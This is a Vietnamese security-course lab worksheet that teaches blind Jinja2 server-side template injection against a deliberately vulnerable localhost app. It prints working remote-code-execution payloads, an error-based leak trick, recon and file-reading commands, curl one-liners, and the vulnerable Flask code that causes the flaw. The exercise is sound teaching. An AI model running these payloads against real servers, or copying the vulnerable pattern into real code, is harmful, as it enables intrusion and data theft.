# CP1 — Từ ô search đến RCE: câu chuyện của một Blind SSTI

> **Lab:** `lab01-successful-errors` · **Site mục tiêu:** MangaVerse (`http://localhost:5000`)
> **Thời lượng:** 60–90 phút · **Công cụ:** DevTools của trình duyệt, Burp Suite (hoặc `curl`)
> **An toàn:** Lab chỉ chạy trên `localhost` trong Docker. Flag là giả. Mọi kỹ thuật ở đây **chỉ được dùng trong phạm vi lab này**.

---

## Đọc trước khi làm: ta sẽ học được gì?

Hết CP1, ta phải tự trả lời được **ba câu** — và trả lời bằng lời của mình, không phải bằng cách chỉ vào payload:

1. Nhìn vào đâu để biết một ô nhập liệu đang **thực thi** input như template, chứ không chỉ **hiển thị** nó?
2. Khi site "câm" (không in kết quả ra cho attacker), tại sao **lỗi** lại trở thành kênh rò dữ liệu duy nhất?
3. Từ một biến vô hại (`config`) trong template, làm cách nào leo tới việc **chạy lệnh shell** trên server?

Đây không phải bài "gõ payload cho ra flag". Payload chỉ là hệ quả. Cái ta cần mang về là **lối tư duy**: quan sát → đặt giả thuyết → ép hệ thống trả lời.
 
---

## Phần 0 — Dựng lab

```bash
cd lab/lab01-successful-errors
./script.sh up          # victim chạy ở http://localhost:5000/
```

Mở trình duyệt vào `http://localhost:5000/`. ta sẽ thấy một lưới truyện tranh với một **ô search**. Trông vô hại. Đó chính là cái bẫy.

---

## Câu hỏi 1 — Ô search này chỉ *tìm kiếm*, hay nó *chạy code*?

Trước khi đụng tới công cụ nào, hãy làm một thí nghiệm rẻ tiền nhất: **so sánh hai lần gõ**.

Mở **DevTools → tab Network** (phím `F12`), rồi:

- **Lần 1:** gõ `hello` vào ô search.
- **Lần 2:** gõ `{{ 7*7 }}` vào ô search.

> **Dừng lại — Dự đoán?**
> Nếu ô search chỉ tìm kiếm thuần túy, thì cả hai lần server đều nên xử lý như *chữ*: `hello` và `{{ 7*7 }}` chẳng khác gì nhau, cùng trả về "không tìm thấy". Nếu kết quả **khác nhau**, tức là chuỗi `{{ 7*7 }}` được đối xử **đặc biệt** — dấu hiệu đầu tiên của template injection.

**Điều thực sự xảy ra:** cả hai request đều trả về `200`. Nhìn thì có vẻ giống nhau. Nhưng đó chính là vấn đề của bài này — và là lý do ta phải qua **Câu hỏi 2**. Muốn moi ra bằng chứng dứt khoát rằng code *đang chạy*, ta phải ép nó vấp.

Hãy đổi payload sang một biểu thức **chắc chắn gây lỗi nếu bị đưa đi tính toán**:

- **Lần 3:** gõ `{{ 7/'7' }}`.

> **Dự đoán**
> `7/'7'` là "lấy số 7 chia cho chữ '7'". Nếu server coi đây là *chữ*, nó lưu lại bình thường → `200`. Nếu server *tính toán* biểu thức này, Python sẽ nổ vì không chia số cho chuỗi được.

**Kết quả:** request trả về `500`. Mở tab **Response/Preview**, ta thấy dòng lỗi:

```
unsupported operand type(s) for /: 'int' and 'str'
```

Đây là **Câu hỏi 1**. Cùng một ô nhập liệu: chữ thường thì yên, còn biểu thức template thì làm server *nổ đúng kiểu một phép chia bị sai*. Server không lưu chuỗi input — nó **đưa chuỗi đi tính**. Vậy là:

> **Kết luận Câu hỏi 1:** input đang bị **thực thi như một template**, không phải lưu như dữ liệu. Đây là **Server-Side Template Injection (SSTI)**.

---

## Câu hỏi 2 — Payload "đúng" cho `200`, payload "sai" cho `500`. Kênh rò nằm ở đâu?

Thử lại `{{ 7*'7' }}` (dấu **nhân**, không phải chia):

> **Dự đoán**
> Trong Python, `7 * '7'` là hợp lệ — nó lặp chuỗi ra `'7777777'`. Vậy biểu thức này **tính thành công**. Câu hỏi là: ta có *thấy* kết quả `7777777` không?

**Kết quả:** `200`, và... không thấy `7777777` đâu cả. Server nhận kết quả rồi **nuốt** luôn, không in ra.

Đây chính là định nghĩa của **Blind SSTI** (SSTI mù):

- Payload **hợp lệ** → tính đúng → server nuốt output → ta chỉ thấy `200` kèm một thông báo chung, không có `7777777`.
- Payload **gây lỗi** → Python ném exception → và ở app này, exception bị *nhét thẳng vào response*.

Hãy nhìn đoạn code của victim (mở `victim/app.py`) để hiểu vì sao:

```python
try:
    return render_template_string(content)        # (1) chạy input như template
except Exception as e:
    return f'<pre>Error: {str(e)}</pre>', 500      # (2) in nguyên exception ra body
```

Dòng `(1)` là **nguồn của lỗ hổng**: `render_template_string` biến chuỗi từ ô search thành template Jinja2 và thực thi. Dòng `(2)` mới là thứ biến lỗ hổng "mù" thành "nhìn thấy được": `str(e)` bê **nội dung của exception** — thường chứa dữ liệu gây lỗi — nhét vào body trả về.

> **Vì sao chuyện này quan trọng?**
> Với một attacker, `200` là *im lặng* — không biết gì. `500` là *tiếng nói*. Nghịch lý cốt lõi của kỹ thuật "successful errors": **ta không cần server trả kết quả cho ta; ta chỉ cần server báo lỗi, và làm cho thông báo lỗi đó chứa đúng thứ ta muốn đọc.** Nói cách khác, ta biến kênh báo lỗi (vốn để lập trình viên debug) thành **kênh exfiltrate dữ liệu**.
>
> Ghi nhớ câu này, nó là linh hồn của cả CP1: **"Không đọc được output? Vậy thì ép lỗi, và bắt lỗi phải mang dữ liệu ra."**

> **Kết luận Câu hỏi 2:** vì render thành công bị nuốt (blind), kênh rò duy nhất là **thông báo lỗi**. Mọi bước sau đây đều xoay quanh việc **cố tình gây lỗi** sao cho lỗi đó bê được dữ liệu ta cần ra ngoài.

---

## Câu hỏi 3 — Đây là template engine nào? (Đọc "ngôn ngữ của lỗi")

Trước khi khai thác, ta cần biết mình đang đối mặt với engine gì: Jinja2 (Python)? Twig (PHP)? Freemarker (Java)? Cách khai thác khác nhau hoàn toàn.

**Cách fingerprint kinh điển là nhìn *output*** — ví dụ `{{7*7}}` ra `49` thì là engine dạng expression, còn `{{7*'7'}}` ra `7777777` là đặc trưng Python/Jinja2. Nhưng ở đây ta **mù** — output bị nuốt. Nên ta phải đổi chiến thuật: **fingerprint bằng chữ ký của lỗi**.

Từ đây, ta chuyển sang **Burp Repeater**. Lý do đổi công cụ:

> **Setup:** trỏ proxy trình duyệt vào Burp (`127.0.0.1:8080`) hoặc dùng *Burp embedded browser*. Mục tiêu là **HTTP localhost** nên **không cần cài CA cert**. Bắt request `/render?content=...` trong Proxy history → chuột phải → **Send to Repeater** (`Ctrl+R`).

Bây giờ gửi lần lượt vài payload "thăm dò" và **đọc lời lẽ của lỗi**. Nguyên tắc: mỗi engine có cách xử lý lỗi khác nhau.

> **ta dự đoán gì?**
> Nếu backend là Python/Jinja2, delimiter `{{ }}` và `{% %}` sẽ có ý nghĩa, còn `${...}` (Java) hay `<%= %>` (Ruby/JS) thì vô nghĩa. Và khi xảy ra, lỗi sẽ mang **tên kiểu dữ liệu của Python** (`int`, `str`, `ZeroDivisionError`...).

Kết quả thực nghiệm (bảng tra chi tiết ở **Phụ lục A**), nhưng đây là hai bằng chứng quyết định:

- Gõ `{% bad %}` → `500` với `Encountered unknown tag 'bad'.`
  Đây là **cách nói riêng của Jinja2**. (Django sẽ nói `Invalid block tag`; Twig sẽ nói `Unknown "bad" tag`.)
- Gõ `{{ 7/'0' }}` → `500` với `unsupported operand type(s) for /: 'int' and 'str'`
  Cụm `'int' and 'str'` là **TypeError gốc của Python**, không engine PHP/Java nào phát ra như vậy.

> **Kết luận Câu hỏi 3:** delimiter `{{ }}`/`{% %}` có tác dụng **và** lỗi nói bằng "tiếng Python" ⇒ engine là **Jinja2 chạy trên Python**.
> Bài học blind quan trọng: **ngôn ngữ của lỗi tố cáo backend**. Ta chốt được engine mà chưa hề nhìn thấy một dòng output "thành công" nào.

---

## Câu hỏi 4 — Từ một biến vô hại tới lệnh shell: leo cầu thang gadget

**Đây là phần đáng giá nhất của cả CP1.** Mục tiêu ở đây là hiểu *cơ chế*, để tự dựng được payload khi gặp môi trường khác.

Vấn đề đặt ra: Jinja2 chỉ cho ta vài biến "sống" trong template (như `config` — object cấu hình của Flask). Nó **không** đưa sẵn `os` hay hàm chạy lệnh. Vậy làm sao từ `config` với tới được `os.popen`? Câu trả lời nằm ở một cơ chế của Python: **mọi object đều có "backdoor" đi lên lớp và module định nghĩa ra nó.** Ta leo từng nấc:

1. **`config`** — điểm xuất phát: một object bình thường Jinja đưa cho ta.
2. **`config.__class__`** — mọi object trong Python đều biết lớp của nó. Bước này đưa ta từ *một instance* lên tới *lớp* `Config`.
3. **`.__init__`** — hàm khởi tạo của lớp. Điểm mấu chốt: **trong Python, mọi hàm đều mang theo một cuốn sổ tay `.__globals__`** — chính là bảng các biến toàn cục của *file đã định nghĩa ra hàm đó*.
4. **`.__globals__`** — mở cuốn sổ tay ấy ra. Hàm `Config.__init__` được định nghĩa trong file `flask/config.py`, mà file đó có `import os` ở đầu. Nên trong `__globals__` này, **`os` nằm sẵn ở đó**.
5. **`['os']`** — lấy module `os` ra khỏi cuốn sổ.
6. **`.popen('lệnh').read()`** — chạy lệnh shell và đọc kết quả.

Ghép lại thành đường đi:

```
config → __class__ → __init__ → __globals__ → ['os'] → popen(cmd).read()
```

> **Bài học cốt lõi (đừng bỏ qua):**
> Đường đi trên **không phải cheat sheet để học thuộc**. Nó là một minh họa cho nguyên lý: **một tham chiếu object sống trong template = cánh cửa mở ra toàn bộ runtime của ứng dụng.** Từ *bất kỳ* object nào, ta có thể leo `__class__ → __mro__ → __subclasses__ → ...` hoặc `__init__ → __globals__ → ...` để chạm tới các module nguy hiểm.
> `config...__globals__['os']` chỉ là **một** con đường. `''.__class__.__mro__[1].__subclasses__()` là một con đường khác cũng tới đích. Hiểu nguyên lý "leo instance → class → module → import nguy hiểm" thì ta tự chế được payload cho mọi tình huống, không cần chép.

### Còn một mảnh ghép nữa: làm sao "nhét" output vào body lỗi?

Ta có lệnh chạy được, nhưng nhớ là mình **mù** — nếu payload chạy trơn tru thì output lại bị nuốt (Câu hỏi 2). Cần một mẹo: **ép output của lệnh trở thành nguyên nhân gây lỗi**, để nó lọt vào `str(e)`.

Mẹo dùng ở đây là `[].index(x)`:

> Vì sao `[].index(x)` moi được dữ liệu?
> `[].index(x)` nghĩa là "tìm phần tử `x` trong danh sách rỗng". Danh sách rỗng thì chẳng chứa gì → Python ném `ValueError` với thông báo: **`'<đúng nội dung của x>' is not in list`**. Nếu `x` chính là output của lệnh shell, thì output đó bị **in nguyên văn** vào thông báo lỗi → chui vào `str(e)` → hiện ra trong body `500`.
> Nói cách khác: `[].index()` là cái phễu biến "kết quả lệnh" thành "nội dung của một exception có thể đọc được".

Payload hoàn chỉnh có dạng (chỉ đổi phần lệnh trong `popen('...')`):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('LỆNH').read()) }}
```

> **Kết luận Câu hỏi 4:** ta ghép hai ý tưởng — (a) *leo object để chạm `os`* và (b) *dùng `[].index()` để ép output thành lỗi đọc được* — thành một cỗ máy chạy được lệnh tùy ý và đọc kết quả qua kênh lỗi.

---

## Câu hỏi 5 — Flag nằm ở đâu? (Recon — không cho sẵn đường dẫn)

Ta đã có RCE, nhưng **chưa ai nói flag nằm đâu**. Một pentester thật không có "đáp án" — họ phải tự dò. Giờ ta đổi phần `LỆNH` trong payload thành các lệnh trinh sát, và mỗi lệnh thu hẹp dần vùng tìm kiếm.

Đi theo bốn nấc, mỗi nấc trả lời một câu hỏi cụ thể:

1. **"Mình đang ở đâu, quyền gì?"** → `pwd` và `id`.
   > Dự đoán rồi thử. Kết quả: `/app` và `uid=0(root)`. Ta đang đứng ở thư mục `/app`, chạy dưới quyền **root** — nghĩa là đọc được gần như mọi thứ.

2. **"Thư mục hiện tại có gì?"** → `ls -la /app`.
   > Kết quả để ý thấy một thư mục lạ: **`secret/`**. Đáng ngờ.

3. **"Trong `secret/` có gì?"** → `ls -la /app/secret`.
   > Lộ ra **`flag_task2.txt`**. Đây là path của flag thứ nhất.

4. **"Còn flag nào ngoài `/app` không?"** → quét toàn hệ thống:
   `find / -name "*flag*" 2>/dev/null`.
   > Kết quả: `/app/secret/flag_task2.txt` **và** `/flag_rce.txt`. Flag RCE nằm ở **gốc filesystem** (`/`), *ngoài* thư mục `/app` — nếu chỉ `ls` trong `/app` thì đã bỏ sót.

Ba payload recon tương ứng (URL-encode trước khi gửi — trong Burp: bôi đen → `Ctrl+U`):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('pwd').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('ls -la /app').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('find / -name "*flag*" 2>/dev/null').read()) }}
```

> **Vì sao `find` moi được nhiều dòng?**
> `ValueError` in nguyên văn chuỗi `x`, kể cả khi `x` dài nhiều dòng (có `\n`). Nên output nhiều dòng của `ls`/`find` vẫn lọt **trọn vẹn** vào `'...' is not in list`. Oracle này không bị giới hạn một dòng.
>
> **Bản recon "thuần Python" (khớp report):** thay vì shell, có thể liệt kê thư mục trực tiếp bằng chính module `os` vừa leo tới — `[].index(config.__class__.__init__.__globals__['os'].listdir('.'))` → ép `ValueError` in ra danh sách file trong thư mục hiện tại. Cùng một oracle, không cần spawn shell.
>
> **Đường recon thay thế:** `cat /app/app.py` — comment ở đầu file source thường liệt kê luôn vị trí các flag. Đọc code cũng là recon.

> **Kết luận Câu hỏi 5:** ta **tự định vị** hai flag qua chính kênh lỗi, không dựa vào đường dẫn cho sẵn — đúng tinh thần recon thật.

---

## Câu hỏi 6 — Lấy flag (Exfil)

Giờ chỉ việc `cat` đúng những path **vừa tìm được** ở Câu hỏi 5 (không phải hằng số ai đó đưa sẵn):

```
{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /app/secret/flag_task2.txt').read()) }}
{{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}
```

Response là **nguyên văn server trả** — không tô vẽ, ta tự soi flag trong body `500`:

```text
HTTP/1.1 500 INTERNAL SERVER ERROR
...
<pre>Error: 'FLAG{RCE_0wn3d_09c52bcf9b98}' is not in list</pre>
```

Payload đầu cho ra `FLAG{SSTI_BASIC_...}`; payload sau cho ra `FLAG{RCE_0wn3d_...}`.

> **Cờ theo MSSV (tùy chọn):** phần đuôi (sau prefix) là HMAC theo `MSSV` — nếu bạn dựng lab với `MSSV=...` thì cờ mang dấu riêng, không đặt thì dùng giá trị mặc định (`09c52bcf9b98` ở trên chỉ là của môi trường mặc định). Đây chỉ là **cá nhân hóa**, *không phải* cơ chế chống gian lận (secret nằm công khai trong repo). Cờ bạn `cat` được cũng chính là cờ dùng để **tự kiểm** ở `/check` (tùy chọn, bước dưới).

> **Fallback không cần Burp (`curl`):**
> ```bash
> # fingerprint (ép lỗi 500)
> curl -s "http://localhost:5000/render?content=%7B%7B7/%270%27%7D%7D"
>
> # recon: mình đang ở đâu
> curl -sG "http://localhost:5000/render" --data-urlencode \
>   "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('pwd').read()) }}"
>
> # tìm path flag
> curl -sG "http://localhost:5000/render" --data-urlencode \
>   "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('find / -name \"*flag*\" 2>/dev/null').read()) }}"
>
> # exfil
> curl -sG "http://localhost:5000/render" --data-urlencode \
>   "content={{ [].index(config.__class__.__init__.__globals__['os'].popen('cat /flag_rce.txt').read()) }}"
> ```

---

## Kiểm chứng tự động

Không muốn làm tay từng bước? Có script kiểm chứng nhanh:

```bash
./script.sh run
# → evidence/insecure/summary.json:
#   engineLeaked / sstiLeak / rceLeak / errorLeaked = true
```

Bốn cờ này tương ứng bốn điều ta đã chứng minh: nhận diện được engine, rò được flag SSTI, rò được flag RCE, và xác nhận kênh lỗi đúng là kênh rò.

---

## Bài nộp

Bài nộp là **ảnh chụp Burp Repeater của toàn bộ quá trình khai thác** (không phải chỉ mỗi cái flag), thể hiện được:

1. **Một bước recon** (`pwd` / `ls` / `find`) cho thấy ta *tự định vị* path flag qua kênh lỗi — không dùng đường dẫn cho sẵn.
2. **Hai flag** `FLAG{SSTI_BASIC_...}` và `FLAG{RCE_0wn3d_...}` (đuôi theo MSSV nếu bạn có đặt) sau khi `cat` đúng path đó.

> **Tự kiểm (tùy chọn):** dán cờ vừa rò vào endpoint tự chấm — `GET /check/task2?flag=FLAG{SSTI_BASIC_...}` → `✅ CORRECT — task2: +30đ` (tương tự `task3`). Chỉ để bạn tự xác nhận đã đọc đúng cờ; **không thay** cho ảnh chụp quá trình.

Kèm **một đoạn giải thích "tại sao"** (3–5 câu), trả lời được: ô search đưa input vào `render_template_string` nên chuỗi bị chạy như Jinja2; render thành công bị nuốt (blind); `str(e)` biến mọi exception thành kênh rò; và `[].index(<data>)` ép `ValueError` để nhét output lệnh vào chính thông báo lỗi.

> **Tiêu chí chấm:** phần "tại sao" **quan trọng hơn** phần payload. Một bài chép đúng payload nhưng không giải thích được cơ chế sẽ bị coi là chưa đạt CP1.

---

## Câu hỏi thảo luận

1. Vì sao kỹ thuật "successful errors" hoạt động **dù server không hề render kết quả** cho attacker? (Gợi ý: phân biệt "kênh output" và "kênh lỗi".)
2. Nếu ta là người phòng thủ và chỉ được nhìn **Burp/log history**, tín hiệu nào tố cáo một SSTI ẩn? (Gợi ý: tên endpoint, tỷ lệ `500` bất thường trên một tham số cụ thể.)
3. `[].index(x)` khác gì các oracle khác như `ZeroDivisionError` hay `KeyError` về **khả năng nhét dữ liệu** vào thông báo lỗi? Oracle nào cho ta đọc được nhiều byte nhất, và vì sao?
4. (Mở rộng sang CP tiếp theo) Nếu app **tắt** việc in `str(e)` ra body — chỉ trả `500` trống — thì kênh rò biến mất chưa? Còn cách nào khác để "nhìn thấy" blind SSTI không? (Gợi ý: thời gian phản hồi.)

---

## Phụ lục A — Cheat-sheet tra cứu nhanh

*Bảng dưới đây để tra khi làm, không phải để đọc theo trình tự. Mạch học nằm ở phần thân bài phía trên.*

### A.1 — Fingerprint engine bằng chữ ký lỗi (vì blind)

| Payload `content=` | Response | Suy ra |
| --- | --- | --- |
| `{{7*7}}`, `{{7*'7'}}` | `200` (nuốt output) | Không fingerprint được bằng output → dùng chữ ký lỗi |
| `${7*7}`, `<%= 7*7 %>` | `200`, không lỗi | Engine không dùng `${}`/`<%=` → loại Freemarker/Thymeleaf (Java), ERB/EJS (Ruby/JS) |
| `{{` (thiếu đóng) | `500` `unexpected 'end of template'` | Delimiter `{{ }}` + cách nói của Jinja2 |
| `{% bad %}` | `500` `Encountered unknown tag 'bad'.` | **Chữ ký Jinja2** (Django: `Invalid block tag`; Twig: `Unknown "bad" tag`) |
| `{{7/'0'}}` | `500` `unsupported operand ... 'int' and 'str'` | **TypeError gốc Python** → backend Python → loại Twig (PHP) |
| `{{7/0}}` | `500` `division by zero` | `ZeroDivisionError` của Python |

**Chốt:** delimiter `{{ }}`/`{% %}` có tác dụng **và** lỗi nói "tiếng Python" ⇒ **Jinja2 (Python)**.

### A.2 — Cỗ máy exfil qua kênh lỗi

| Mảnh ghép | Vai trò |
| --- | --- |
| `config.__class__.__init__.__globals__['os']` | Leo từ object sống tới module `os` (chạy lệnh) |
| `.popen('cmd').read()` | Chạy lệnh shell, đọc output dạng chuỗi |
| `[].index(<chuỗi>)` | Ép `ValueError`, in nguyên văn chuỗi vào thông báo lỗi (kể cả nhiều dòng) |
| `str(e)` trong app | Bê thông báo lỗi đó vào body `500` để attacker đọc |

### A.3 — Lộ trình recon (thu hẹp dần vùng tìm)

| Lệnh trong `popen('...')` | Trả về | Ý nghĩa |
| --- | --- | --- |
| `pwd`, `id` | `/app` · `uid=0(root)` | Đang ở `/app`, chạy root |
| `ls -la /app` | thấy `secret/` | Có thư mục đáng ngờ |
| `ls -la /app/secret` | `flag_task2.txt` | Path flag SSTI |
| `find / -name "*flag*" 2>/dev/null` | `/app/secret/flag_task2.txt` · `/flag_rce.txt` | Flag RCE nằm ngoài `/app` |

### A.4 — Checklist PASS (dùng để tự chấm)

| Kiểm tra | PASS khi thấy | Chứng minh điều gì |
| --- | --- | --- |
| `{{ 7*'7' }}` | `200`, không lỗi | Render thành công bị nuốt → blind |
| `{{ 7/'0' }}` | `500` + `'int' and 'str'` | Backend Python/Jinja2 |
| Recon `pwd`/`find` | `500` + `/app` · `/flag_rce.txt` | Tự định vị path qua kênh lỗi |
| Exfil `cat` | `500` + `FLAG{SSTI_BASIC...}` / `FLAG{RCE_0wn3d...}` | Đọc đúng path vừa tìm |
